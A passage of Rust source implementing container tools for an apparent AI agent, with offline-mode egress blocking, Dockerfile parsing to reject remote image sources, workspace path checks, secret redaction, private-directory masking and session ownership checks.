//! Container Tool Implementations
//!
//! Individual tool implementations for container management.

use anyhow::{Context, Result};
use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::process::Stdio;
use tokio::process::Command;

use super::runtime::{
    get_runtime, is_selinux_enforcing, resolve_compose_command, runtime_capabilities,
    ContainerRuntime, RuntimeCapabilities,
};
use super::validation::{
    is_valid_memory, is_valid_user, validate_port_mapping, validate_volume_spec,
};
use crate::safety::process_env::SanitizedEnvExt;
use crate::tools::argv_guard::{reject_flag_like_operand, reject_flag_like_operands};
use crate::tools::process_guard::{run_command_bounded, BoundedCommandOutput, CommandRunError};
use crate::tools::Tool;

const DEFAULT_CONTAINER_CMD_TIMEOUT_SECS: u64 = 120;
const MAX_CONTAINER_CMD_OUTPUT_BYTES: usize = 10 * 1024 * 1024;

/// Mandatory CLI flags enforced on `docker run` / `podman run` in `--offline` mode (`A-P2-6`).
pub(crate) const OFFLINE_CONTAINER_RUN_FLAGS: &[&str] = &["--pull=never", "--network=none"];

/// Mandatory CLI flags enforced on `docker build` / `podman build` in `--offline` mode (`A-P2-6`).
pub(crate) const OFFLINE_CONTAINER_BUILD_FLAGS: &[&str] = &["--network=none", "--pull=false"];

fn enforce_offline_container_daemon_env(operation: &str, target: &str) -> Result<()> {
    if !crate::boot::offline_fallback::is_process_offline_mode() {
        return Ok(());
    }
    for key in ["DOCKER_HOST", "CONTAINER_HOST"] {
        if let Some(os_val) = std::env::var_os(key) {
            let Some(raw) = os_val.to_str() else {
                return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                    operation,
                    format!("{target} ({key})"),
                    format!(
                        "non-UTF-8 `{key}` container daemon endpoint is blocked in `--offline` mode"
                    ),
                ));
            };
            let trimmed = raw.trim();
            if !trimmed.is_empty()
                && !crate::tools::is_offline_local_or_loopback_daemon_host(trimmed)
            {
                return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                    operation,
                    format!("{target} ({key}={trimmed})"),
                    format!(
                        "non-loopback remote `{key}` container daemon endpoint is blocked in `--offline` mode"
                    ),
                ));
            }
        }
    }
    if let Some(os_val) = std::env::var_os("DOCKER_CONTEXT") {
        let Some(raw) = os_val.to_str() else {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("{target} (DOCKER_CONTEXT)"),
                "non-UTF-8 `DOCKER_CONTEXT` is blocked in `--offline` mode",
            ));
        };
        let trimmed = raw.trim();
        if !trimmed.is_empty() && !trimmed.eq_ignore_ascii_case("default") {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("{target} (DOCKER_CONTEXT={trimmed})"),
                "non-default `DOCKER_CONTEXT` is blocked in `--offline` mode",
            ));
        }
    }
    if let Some(os_val) = std::env::var_os("CONTAINER_CONNECTION") {
        let Some(raw) = os_val.to_str() else {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("{target} (CONTAINER_CONNECTION)"),
                "non-UTF-8 `CONTAINER_CONNECTION` is blocked in `--offline` mode",
            ));
        };
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("{target} (CONTAINER_CONNECTION={trimmed})"),
                "remote Podman `CONTAINER_CONNECTION` is blocked in `--offline` mode",
            ));
        }
    }
    if let Some(os_val) = std::env::var_os("DOCKER_CONFIG") {
        let Some(raw) = os_val.to_str() else {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("{target} (DOCKER_CONFIG)"),
                "non-UTF-8 `DOCKER_CONFIG` is blocked in `--offline` mode",
            ));
        };
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            let p = std::path::Path::new(trimmed);
            let resolved = if p.is_absolute() {
                p.to_path_buf()
            } else {
                crate::tools::workspace_root::anchor_path(p)
            };
            crate::tools::validate_offline_docker_config_dir(
                &resolved,
                operation,
                &format!("{target} (DOCKER_CONFIG={trimmed})"),
            )?;
        }
    }
    Ok(())
}

fn validate_offline_container_pull_and_network_args(
    tool_name: &str,
    args: &Value,
    is_build: bool,
) -> Result<()> {
    if let Some(net) = args.get("network").and_then(|v| v.as_str()) {
        if !net.trim().eq_ignore_ascii_case("none") {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                tool_name,
                net,
                "only `network: \"none\"` is permitted in `--offline` mode",
            ));
        }
    }
    if let Some(pull_val) = args.get("pull") {
        let disallowed = match pull_val {
            Value::Bool(b) => *b,
            Value::String(s) => !matches!(
                s.trim().to_ascii_lowercase().as_str(),
                "false" | "never" | "0" | "no"
            ),
            _ => true,
        };
        if disallowed {
            let target = pull_val
                .as_str()
                .map(str::to_string)
                .unwrap_or_else(|| pull_val.to_string());
            let flag_hint = if is_build {
                "`--pull=false`"
            } else {
                "`--pull=never`"
            };
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                tool_name,
                target,
                format!(
                    "remote container registry image pulls are disabled in `--offline` mode ({flag_hint} enforced)"
                ),
            ));
        }
    }
    if !is_build {
        if let Some(ports) = args.get("ports").and_then(|v| v.as_array()) {
            if let Some(first_port) = ports.iter().find_map(|p| p.as_str()) {
                return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                    tool_name,
                    first_port,
                    "port mappings cannot be published when `--network=none` is enforced in `--offline` mode",
                ));
            }
        }
    }
    Ok(())
}

struct ParsedDockerfileLogical {
    escape_char: char,
    syntax_image: Option<String>,
    instructions: Vec<String>,
}

fn parse_dockerfile_logical_instructions(dockerfile_text: &str) -> Result<ParsedDockerfileLogical> {
    let content = dockerfile_text
        .strip_prefix('\u{feff}')
        .unwrap_or(dockerfile_text);
    let mut escape_char = '\\';
    let mut syntax_image: Option<String> = None;
    let mut in_directives = true;
    let mut instructions: Vec<String> = Vec::new();
    let mut logical_line = String::new();

    for raw_line in content.lines() {
        let trimmed_start = raw_line.trim_start();
        if in_directives {
            if let Some(after_hash) = trimmed_start.strip_prefix('#') {
                if let Some((raw_k, raw_v)) = after_hash.split_once('=') {
                    let key_low = raw_k.trim().to_ascii_lowercase();
                    if matches!(key_low.as_str(), "escape" | "syntax" | "check") {
                        let unquoted = raw_v.trim().trim_matches(|c| c == '"' || c == '\'').trim();
                        if key_low == "escape" {
                            let mut chars = unquoted.chars();
                            match (chars.next(), chars.next()) {
                                (Some(c @ ('\\' | '`')), None) => {
                                    escape_char = c;
                                }
                                _ => {
                                    return Err(
                                        crate::boot::offline_fallback::offline_egress_blocked_error(
                                            "container_build",
                                            unquoted,
                                            "invalid Dockerfile `# escape=` directive cannot be parsed safely in `--offline` mode",
                                        ),
                                    );
                                }
                            }
                        } else if key_low == "syntax" && !unquoted.is_empty() {
                            syntax_image = Some(unquoted.to_string());
                        }
                        continue;
                    }
                }
                in_directives = false;
                continue;
            }
            in_directives = false;
        }

        // Comment lines are ignored even inside multi-line instruction continuations.
        if trimmed_start.starts_with('#') {
            continue;
        }

        let trimmed = trimmed_start.trim_end();
        if trimmed.is_empty() {
            if !logical_line.is_empty() {
                instructions.push(std::mem::take(&mut logical_line));
            }
            continue;
        }

        if let Some(without_cont) = trimmed.strip_suffix(escape_char) {
            logical_line.push_str(without_cont);
            logical_line.push(' ');
            continue;
        }

        logical_line.push_str(trimmed);
        instructions.push(std::mem::take(&mut logical_line));
    }

    if !logical_line.is_empty() {
        instructions.push(logical_line);
    }

    Ok(ParsedDockerfileLogical {
        escape_char,
        syntax_image,
        instructions,
    })
}

fn split_dockerfile_words(line: &str, escape_char: char) -> Vec<String> {
    let mut words = Vec::new();
    let mut cur = String::new();
    let mut in_token = false;
    let mut quote: Option<char> = None;
    let mut chars = line.chars().peekable();

    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            } else if q == '"' && c == escape_char {
                if let Some(&next_c) = chars.peek() {
                    if next_c == '"' || next_c == escape_char {
                        cur.push(chars.next().unwrap());
                    } else {
                        cur.push(c);
                    }
                } else {
                    cur.push(c);
                }
            } else {
                cur.push(c);
            }
        } else if c.is_ascii_whitespace() {
            if in_token {
                words.push(std::mem::take(&mut cur));
                in_token = false;
            }
        } else if c == '"' || c == '\'' {
            in_token = true;
            quote = Some(c);
        } else {
            in_token = true;
            cur.push(c);
        }
    }

    if in_token {
        words.push(cur);
    }
    words
}

fn expand_dockerfile_vars(
    raw: &str,
    vars: &std::collections::HashMap<String, Option<String>>,
    depth: usize,
) -> String {
    if depth > 16 || !raw.contains('$') {
        return raw.to_string();
    }
    let mut out = String::with_capacity(raw.len());
    let mut i = 0usize;
    while i < raw.len() {
        let rest = &raw[i..];
        let Some(ch) = rest.chars().next() else {
            break;
        };
        if ch != '$' {
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        let after_dollar = &rest[1..];
        if let Some(after_brace) = after_dollar.strip_prefix('{') {
            let mut brace_depth = 1usize;
            let mut close_rel: Option<usize> = None;
            let mut j = 0usize;
            while j < after_brace.len() {
                let s = &after_brace[j..];
                if s.starts_with("${") {
                    brace_depth += 1;
                    j += 2;
                    continue;
                }
                let c = s.chars().next().unwrap();
                if c == '}' {
                    brace_depth -= 1;
                    if brace_depth == 0 {
                        close_rel = Some(j);
                        break;
                    }
                }
                j += c.len_utf8();
            }
            let Some(end_idx) = close_rel else {
                out.push('$');
                i += 1;
                continue;
            };
            let inner = &after_brace[..end_idx];
            let consumed = 2 + end_idx + 1;
            let name_len = inner
                .char_indices()
                .take_while(|&(idx, c)| {
                    if idx == 0 {
                        c.is_ascii_alphabetic() || c == '_'
                    } else {
                        c.is_ascii_alphanumeric() || c == '_'
                    }
                })
                .map(|(idx, c)| idx + c.len_utf8())
                .last()
                .unwrap_or(0);
            if name_len == 0 {
                out.push_str(&rest[..consumed]);
                i += consumed;
                continue;
            }
            let name = &inner[..name_len];
            let op_rest = &inner[name_len..];
            let resolved = vars.get(name).and_then(|v| v.as_deref());
            if op_rest.is_empty() {
                if let Some(val) = resolved {
                    out.push_str(val);
                } else {
                    out.push_str(&rest[..consumed]);
                }
            } else if let Some(fallback) = op_rest.strip_prefix(":-") {
                match resolved {
                    Some(val) if !val.is_empty() => out.push_str(val),
                    _ => out.push_str(&expand_dockerfile_vars(fallback, vars, depth + 1)),
                }
            } else if let Some(fallback) = op_rest.strip_prefix('-') {
                match resolved {
                    Some(val) => out.push_str(val),
                    None => out.push_str(&expand_dockerfile_vars(fallback, vars, depth + 1)),
                }
            } else if let Some(alt) = op_rest.strip_prefix(":+") {
                if resolved.is_some_and(|val| !val.is_empty()) {
                    out.push_str(&expand_dockerfile_vars(alt, vars, depth + 1));
                }
            } else if let Some(alt) = op_rest.strip_prefix('+') {
                if resolved.is_some() {
                    out.push_str(&expand_dockerfile_vars(alt, vars, depth + 1));
                }
            } else {
                out.push_str(&rest[..consumed]);
            }
            i += consumed;
            continue;
        }

        let name_len = after_dollar
            .char_indices()
            .take_while(|&(idx, c)| {
                if idx == 0 {
                    c.is_ascii_alphabetic() || c == '_'
                } else {
                    c.is_ascii_alphanumeric() || c == '_'
                }
            })
            .map(|(idx, c)| idx + c.len_utf8())
            .last()
            .unwrap_or(0);
        if name_len == 0 {
            out.push('$');
            i += 1;
            continue;
        }
        let name = &after_dollar[..name_len];
        if let Some(val) = vars.get(name).and_then(|v| v.as_deref()) {
            out.push_str(val);
        } else {
            out.push('$');
            out.push_str(name);
        }
        i += 1 + name_len;
    }
    out
}

fn validate_offline_dockerfile_no_remote_add(dockerfile_content: &str) -> Result<()> {
    let parsed = parse_dockerfile_logical_instructions(dockerfile_content)?;
    for current_line in &parsed.instructions {
        let mut tokens = split_dockerfile_words(current_line, parsed.escape_char);
        if tokens.is_empty() {
            continue;
        }
        if tokens[0].eq_ignore_ascii_case("ONBUILD") && tokens.len() > 1 {
            tokens.remove(0);
        }
        if tokens[0].eq_ignore_ascii_case("ADD") {
            for tok in &tokens[1..] {
                if tok.starts_with("--") {
                    continue;
                }
                let unquoted = tok.trim_matches(|c| matches!(c, '"' | '\'' | '[' | ']' | ','));
                let lower = unquoted.to_ascii_lowercase();
                let looks_remote_url = lower.starts_with("http://")
                    || lower.starts_with("https://")
                    || lower.starts_with("ftp://")
                    || lower.starts_with("git://")
                    || lower.starts_with("ssh://")
                    || lower.starts_with("git@");
                if looks_remote_url
                    && !crate::boot::offline_fallback::is_offline_loopback_url(unquoted)
                {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        "container_build",
                        unquoted,
                        "Dockerfile `ADD` from a non-loopback remote URL is disabled in `--offline` mode",
                    ));
                }
            }
        }
    }
    Ok(())
}

/// Extract all external base images referenced by `FROM`, `COPY --from=...`,
/// `RUN --mount=...,from=...`, or `# syntax=...` in `dockerfile_text` after
/// resolving `ARG` defaults + `build_args` overrides and filtering out
/// `"scratch"` and in-Dockerfile multi-stage aliases / numeric stage indices.
///
/// Fails closed with `offline_egress_blocked` if any image reference contains
/// an unexpanded `$` variable, is malformed/empty, or if no `FROM` instruction
/// is present.
pub(crate) fn extract_offline_dockerfile_external_base_images(
    dockerfile_text: &str,
    build_args: Option<&serde_json::Map<String, Value>>,
) -> Result<Vec<String>> {
    use std::collections::{HashMap, HashSet};

    let parsed = parse_dockerfile_logical_instructions(dockerfile_text)?;
    let caller_args: HashMap<&str, &str> = build_args
        .map(|m| {
            m.iter()
                .filter_map(|(k, v)| v.as_str().map(|s| (k.as_str(), s)))
                .collect()
        })
        .unwrap_or_default();

    let mut global_args: HashMap<String, Option<String>> = HashMap::new();
    let mut between_from_args: HashMap<String, Option<String>> = HashMap::new();
    let mut stage_vars: HashMap<String, Option<String>> = HashMap::new();
    let mut seen_first_from = false;
    let mut stage_count = 0usize;
    let mut declared_stages: HashSet<String> = HashSet::new();
    let mut external_images: Vec<String> = Vec::new();

    let record_external_image = |raw_ref: &str,
                                 expanded_ref: &str,
                                 declared_stages: &HashSet<String>,
                                 external_images: &mut Vec<String>|
     -> Result<()> {
        let trimmed = expanded_ref.trim();
        if trimmed.contains('$') {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                "container_build",
                raw_ref,
                format!(
                    "container_build refused in --offline mode because Dockerfile image reference '{raw_ref}' contains an unresolved variable ('{trimmed}')"
                ),
            ));
        }
        if trimmed.is_empty()
            || trimmed.starts_with('-')
            || trimmed.chars().any(char::is_whitespace)
        {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                "container_build",
                raw_ref,
                format!(
                    "container_build refused in --offline mode because Dockerfile image reference '{raw_ref}' is empty or malformed"
                ),
            ));
        }
        let low = trimmed.to_ascii_lowercase();
        if low == "scratch" || declared_stages.contains(&low) {
            return Ok(());
        }
        if !external_images.iter().any(|existing| existing == trimmed) {
            external_images.push(trimmed.to_string());
        }
        Ok(())
    };

    if let Some(ref syn_img) = parsed.syntax_image {
        record_external_image(syn_img, syn_img, &declared_stages, &mut external_images)?;
    }

    for instr in &parsed.instructions {
        let mut tokens = split_dockerfile_words(instr, parsed.escape_char);
        if tokens.is_empty() {
            continue;
        }
        if tokens[0].eq_ignore_ascii_case("ONBUILD") && tokens.len() > 1 {
            tokens.remove(0);
        }
        let kw = tokens[0].to_ascii_uppercase();
        match kw.as_str() {
            "ARG" => {
                for spec in &tokens[1..] {
                    let (name, raw_default) = match spec.split_once('=') {
                        Some((k, v)) => (k.trim(), Some(v)),
                        None => (spec.trim(), None),
                    };
                    if name.is_empty() {
                        continue;
                    }
                    if !seen_first_from {
                        let val = if let Some(&override_val) = caller_args.get(name) {
                            Some(override_val.to_string())
                        } else {
                            raw_default.map(|d| expand_dockerfile_vars(d, &global_args, 0))
                        };
                        global_args.insert(name.to_string(), val.clone());
                        between_from_args.insert(name.to_string(), val);
                    } else {
                        let val = if let Some(&override_val) = caller_args.get(name) {
                            Some(override_val.to_string())
                        } else if let Some(d) = raw_default {
                            Some(expand_dockerfile_vars(d, &stage_vars, 0))
                        } else {
                            global_args.get(name).cloned().flatten()
                        };
                        stage_vars.insert(name.to_string(), val.clone());
                        if !global_args.contains_key(name) {
                            between_from_args.insert(name.to_string(), val);
                        }
                    }
                }
            }
            "ENV" => {
                if tokens.len() >= 2 {
                    if tokens[1].contains('=') {
                        for spec in &tokens[1..] {
                            if let Some((k, v)) = spec.split_once('=') {
                                let exp = expand_dockerfile_vars(v, &stage_vars, 0);
                                stage_vars.insert(k.trim().to_string(), Some(exp));
                            }
                        }
                    } else {
                        let val_joined = tokens[2..].join(" ");
                        let exp = expand_dockerfile_vars(&val_joined, &stage_vars, 0);
                        stage_vars.insert(tokens[1].clone(), Some(exp));
                    }
                }
            }
            "FROM" => {
                let mut from_vars = between_from_args.clone();
                for (k, v) in &global_args {
                    from_vars.insert(k.clone(), v.clone());
                }
                let mut idx = 1usize;
                while idx < tokens.len() && tokens[idx].starts_with("--") {
                    idx += 1;
                }
                let Some(raw_image) = tokens.get(idx) else {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        "container_build",
                        instr,
                        "container_build refused in --offline mode because Dockerfile `FROM` instruction is missing a base image",
                    ));
                };
                let expanded_image = expand_dockerfile_vars(raw_image, &from_vars, 0);
                record_external_image(
                    raw_image,
                    &expanded_image,
                    &declared_stages,
                    &mut external_images,
                )?;

                let tail = &tokens[idx + 1..];
                let stage_alias = match tail {
                    [] => None,
                    [as_kw, alias]
                        if as_kw.eq_ignore_ascii_case("AS") && !alias.trim().is_empty() =>
                    {
                        let expanded_alias = expand_dockerfile_vars(alias, &from_vars, 0);
                        let trimmed_alias = expanded_alias.trim();
                        if trimmed_alias.contains('$') || trimmed_alias.is_empty() {
                            return Err(
                                crate::boot::offline_fallback::offline_egress_blocked_error(
                                    "container_build",
                                    alias,
                                    "Dockerfile `FROM ... AS <stage>` alias contains unresolved variable in `--offline` mode",
                                ),
                            );
                        }
                        Some(trimmed_alias.to_ascii_lowercase())
                    }
                    _ => {
                        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                            "container_build",
                            instr,
                            "malformed trailing tokens on Dockerfile `FROM` instruction in `--offline` mode",
                        ));
                    }
                };
                if let Some(alias_low) = stage_alias {
                    declared_stages.insert(alias_low);
                }
                seen_first_from = true;
                stage_count += 1;
                stage_vars.clear();
            }
            "COPY" => {
                for tok in &tokens[1..] {
                    if !tok.starts_with("--") {
                        break;
                    }
                    if tok.len() >= 7 && tok[..7].eq_ignore_ascii_case("--from=") {
                        let raw_src = tok[7..].trim_matches(|c| c == '"' || c == '\'');
                        let expanded_src = expand_dockerfile_vars(raw_src, &stage_vars, 0);
                        let is_numeric_stage = expanded_src
                            .trim()
                            .parse::<usize>()
                            .is_ok_and(|idx| idx < stage_count);
                        if !is_numeric_stage {
                            record_external_image(
                                raw_src,
                                &expanded_src,
                                &declared_stages,
                                &mut external_images,
                            )?;
                        }
                    }
                }
            }
            "RUN" => {
                for tok in &tokens[1..] {
                    if !tok.starts_with("--") {
                        break;
                    }
                    if tok.len() >= 8 && tok[..8].eq_ignore_ascii_case("--mount=") {
                        for kv in tok[8..].split(',') {
                            if let Some((mk, mv)) = kv.split_once('=') {
                                if mk.trim().eq_ignore_ascii_case("from") {
                                    let raw_src = mv.trim().trim_matches(|c| c == '"' || c == '\'');
                                    if raw_src.is_empty() {
                                        continue;
                                    }
                                    let expanded_src =
                                        expand_dockerfile_vars(raw_src, &stage_vars, 0);
                                    let is_numeric_stage = expanded_src
                                        .trim()
                                        .parse::<usize>()
                                        .is_ok_and(|idx| idx < stage_count);
                                    if !is_numeric_stage {
                                        record_external_image(
                                            raw_src,
                                            &expanded_src,
                                            &declared_stages,
                                            &mut external_images,
                                        )?;
                                    }
                                }
                            }
                        }
                    }
                }
            }
            _ => {}
        }
    }

    if !seen_first_from {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            "container_build",
            "Dockerfile",
            "container_build refused in --offline mode because Dockerfile contains no `FROM` instruction",
        ));
    }

    Ok(external_images)
}

const OFFLINE_IMAGE_INSPECT_TIMEOUT_SECS: u64 = 10;

async fn verify_offline_local_image_exists(
    runtime: ContainerRuntime,
    image_ref: &str,
) -> Result<()> {
    enforce_offline_container_daemon_env("container_build", image_ref)?;
    let mut cmd = Command::new(runtime.command());
    cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
    crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
    cmd.stdin(Stdio::null());
    cmd.args(["image", "inspect", "--", image_ref]);

    let present_locally = run_command_bounded(
        cmd,
        std::time::Duration::from_secs(OFFLINE_IMAGE_INSPECT_TIMEOUT_SECS),
        65_536,
    )
    .await
    .is_ok_and(|out| out.status.success());

    if !present_locally {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            "container_build",
            image_ref,
            format!(
                "container_build refused in --offline mode because base image '{}' is not present in the local {} image store (docker/podman build --pull=false would still fetch missing FROM images over the network)",
                image_ref,
                runtime.command()
            ),
        ));
    }
    Ok(())
}

async fn verify_offline_container_network_none(
    runtime: ContainerRuntime,
    container: &str,
) -> Result<()> {
    enforce_offline_container_daemon_env("container_exec", container)?;
    let mut cmd = Command::new(runtime.command());
    cmd.sanitized_env_preserve(crate::safety::process_env::CONTAINER_RUNTIME_ENV);
    crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
    cmd.stdin(Stdio::null());
    cmd.args([
        "container",
        "inspect",
        "--format",
        "{{.HostConfig.NetworkMode}}|{{range $k, $v := .NetworkSettings.Networks}}{{$k}},{{end}}",
        "--",
        container,
    ]);
    let out = run_command_bounded(
        cmd,
        std::time::Duration::from_secs(OFFLINE_IMAGE_INSPECT_TIMEOUT_SECS),
        65_536,
    )
    .await;
    let verified_none = match out {
        Ok(ref res) if res.status.success() => {
            let text = String::from_utf8_lossy(&res.stdout);
            let trimmed = text.trim();
            let (mode, nets_csv) = trimmed.split_once('|').unwrap_or((trimmed, ""));
            mode.trim().eq_ignore_ascii_case("none")
                && nets_csv
                    .split(',')
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .all(|n| n.eq_ignore_ascii_case("none"))
        }
        _ => false,
    };
    if !verified_none {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            "container_exec",
            container,
            format!(
                "container_exec refused in --offline mode because container '{container}' is not verified to run with `--network=none` isolation in {}",
                runtime.command()
            ),
        ));
    }
    Ok(())
}

async fn run_container_cmd(
    cmd: Command,
    timeout_secs: u64,
    context_msg: &'static str,
) -> Result<BoundedCommandOutput> {
    run_command_bounded(
        cmd,
        std::time::Duration::from_secs(timeout_secs),
        MAX_CONTAINER_CMD_OUTPUT_BYTES,
    )
    .await
    .map_err(|e| anyhow::Error::new(e).context(context_msg))
}

/// Validate a model-supplied build/compose path operand: it must not be
/// option-shaped and must pass the same workspace path policy as `file_read`
/// (a build context or compose project outside the workspace would let the
/// runtime read — and bake into an image — files the agent may not touch).
fn validate_container_path(tool: &str, field: &str, path: &str) -> Result<()> {
    reject_flag_like_operand(tool, field, Some(path))?;
    let safety = crate::tools::file::resolve_safety_config(None);
    crate::tools::file::validate_tool_path(&crate::tools::workspace_root::anchor(path), &safety)
        .with_context(|| format!("{tool} `{field}` is outside the allowed paths"))
}

fn validate_container_kv(field_label: &str, key: &str, val: &str) -> Result<()> {
    if key.is_empty() || !key.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        anyhow::bail!(
            "Invalid {field_label} name '{key}'. Only alphanumeric and underscores allowed."
        );
    }
    if val.contains('\0') {
        anyhow::bail!("{field_label} value for '{key}' must not contain null bytes");
    }
    Ok(())
}

fn redacted_stream(raw: &[u8], byte_truncated: bool) -> String {
    crate::safety::redact::redact_stream_before_truncation(
        &String::from_utf8_lossy(raw),
        byte_truncated,
    )
}

fn redacted_stderr(raw: &[u8], byte_truncated: bool) -> String {
    let stream_redacted = redacted_stream(raw, byte_truncated);
    crate::safety::redact::redact_secrets(&stream_redacted).into_owned()
}

fn truncate_redacted_stream_meta(
    redacted: &str,
    max_bytes: usize,
    raw_total_bytes: u64,
    upstream_truncated: bool,
) -> crate::tools::TruncatedOutput {
    let effective_total_bytes = if upstream_truncated {
        raw_total_bytes
    } else {
        redacted.len() as u64
    };
    crate::tools::truncate_output_meta(
        redacted,
        max_bytes,
        effective_total_bytes,
        upstream_truncated,
    )
}

fn reject_private_discovery_in_container_args(tool_name: &str, args: &Value) -> Result<()> {
    if let Some(cmd_val) = args.get("command") {
        if let Some(s) = cmd_val.as_str() {
            if let Some(priv_dir) = super::validation::command_arg_references_private_discovery(s) {
                anyhow::bail!(
                    "Safety error: {tool_name} refuses command referencing private discovery directory '{priv_dir}'"
                );
            }
        } else if let Some(arr) = cmd_val.as_array() {
            for elem in arr {
                if let Some(s) = elem.as_str() {
                    if let Some(priv_dir) =
                        super::validation::command_arg_references_private_discovery(s)
                    {
                        anyhow::bail!(
                            "Safety error: {tool_name} refuses command argument referencing private discovery directory '{priv_dir}'"
                        );
                    }
                }
            }
        }
    }
    if let Some(workdir) = args.get("workdir").and_then(|v| v.as_str()) {
        if let Some(priv_dir) = super::validation::command_arg_references_private_discovery(workdir)
        {
            anyhow::bail!(
                "Safety error: {tool_name} refuses workdir referencing private discovery directory '{priv_dir}'"
            );
        }
    }
    if let Some(env_map) = args.get("env").and_then(|v| v.as_object()) {
        for (_k, v) in env_map {
            if let Some(val_str) = v.as_str() {
                if let Some(priv_dir) =
                    super::validation::command_arg_references_private_discovery(val_str)
                {
                    anyhow::bail!(
                        "Safety error: {tool_name} refuses env value referencing private discovery directory '{priv_dir}'"
                    );
                }
            }
        }
    }
    Ok(())
}

pub(crate) fn ensure_mask_sentinel_paths(
    mask_root: &std::path::Path,
) -> Result<(std::path::PathBuf, std::path::PathBuf)> {
    let empty_dir = mask_root.join("empty_dir");
    let empty_file = mask_root.join("empty_file");
    if !empty_dir.exists() {
        std::fs::create_dir_all(&empty_dir).context("Failed to create read-only mask directory")?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&empty_dir, std::fs::Permissions::from_mode(0o555));
        }
    }
    if !empty_file.exists() {
        std::fs::write(&empty_file, b"").context("Failed to create read-only mask file")?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&empty_file, std::fs::Permissions::from_mode(0o444));
        }
    }
    Ok((empty_dir, empty_file))
}

pub(crate) fn private_dir_mask_mounts_for_host(
    host_dir: &std::path::Path,
    container_dest: &str,
    mask_root: &std::path::Path,
    selinux_shared_relabel: bool,
) -> Result<Vec<String>> {
    let subpaths = super::validation::existing_private_discovery_subpaths(host_dir)?;
    if subpaths.is_empty() {
        return Ok(Vec::new());
    }
    let (empty_dir, empty_file) = ensure_mask_sentinel_paths(mask_root)?;
    let dest_base = container_dest.trim_end_matches('/');
    let mode = if selinux_shared_relabel { "ro,z" } else { "ro" };
    let mut mounts = Vec::with_capacity(subpaths.len());
    for (rel_slash, is_dir) in subpaths {
        let dest = if dest_base.is_empty() {
            format!("/{rel_slash}")
        } else {
            format!("{dest_base}/{rel_slash}")
        };
        let src = if is_dir { &empty_dir } else { &empty_file };
        mounts.push(format!("{}:{dest}:{mode}", src.display()));
    }
    Ok(mounts)
}

fn is_bind_mount_host(host: &str) -> bool {
    host.contains('/') || host.contains('\\') || host.starts_with('.')
}

fn format_bind_volume_for_selinux(spec: &str, selinux_enforcing: bool) -> String {
    if !selinux_enforcing {
        return spec.to_string();
    }
    let Some((host, dest, opts)) = super::validation::parse_volume_spec_parts(spec) else {
        return spec.to_string();
    };
    if !is_bind_mount_host(host) {
        return spec.to_string();
    }
    match opts {
        Some(existing) => {
            if existing.split(',').any(|o| o == "z" || o == "Z") {
                spec.to_string()
            } else {
                format!("{host}:{dest}:{existing},Z")
            }
        }
        None => format!("{host}:{dest}:Z"),
    }
}

fn mask_mounts_for_volume_spec(
    spec: &str,
    mask_root: &std::path::Path,
    selinux_shared_relabel: bool,
) -> Result<Vec<String>> {
    let Some((host_raw, container_dest, _opts)) = super::validation::parse_volume_spec_parts(spec)
    else {
        return Ok(Vec::new());
    };
    let host_dir = if std::path::Path::new(host_raw).is_absolute() {
        std::path::PathBuf::from(host_raw)
    } else {
        crate::tools::workspace_root::current_path().join(host_raw)
    };
    private_dir_mask_mounts_for_host(&host_dir, container_dest, mask_root, selinux_shared_relabel)
}

fn ensure_session_owns_container(
    registry: &crate::resources::ResourceRegistry,
    target: &str,
    tool_name: &str,
) -> Result<String> {
    let session = registry.session().id.as_str();
    let is_short_hex = target.len() >= 12 && target.chars().all(|c| c.is_ascii_hexdigit());
    for res in registry.unreleased() {
        if res.session != session {
            continue;
        }
        if let crate::resources::ResourceHandle::Container { id, .. } = &res.handle {
            let id_matches =
                !id.is_empty() && (id == target || (is_short_hex && id.starts_with(target)));
            let name_matches = res
                .label
                .split_once(' ')
                .is_some_and(|(_, recorded_name)| recorded_name == target);
            if id_matches || name_matches {
                return Ok(res.id);
            }
        }
    }
    anyhow::bail!(
        "Safety error: {tool_name} refuses container '{target}': container was not registered by this session"
    )
}

fn ensure_session_owns_compose(
    registry: &crate::resources::ResourceRegistry,
    dir: &std::path::Path,
    file: &Option<String>,
) -> Result<()> {
    let session = registry.session().id.as_str();
    let owned = registry.unreleased().into_iter().any(|r| {
        r.session == session
            && matches!(
                &r.handle,
                crate::resources::ResourceHandle::Compose { dir: d, file: f, .. }
                    if *d == *dir && (f == file || file.is_none())
            )
    });
    if !owned {
        anyhow::bail!(
            "Safety error: compose_down refuses project '{}': compose project was not registered by this session",
            dir.display()
        );
    }
    Ok(())
}

fn is_credential_or_private_dir_name(name: &std::ffi::OsStr) -> bool {
    crate::safety::source_context::is_private_discovery_dir_name(name)
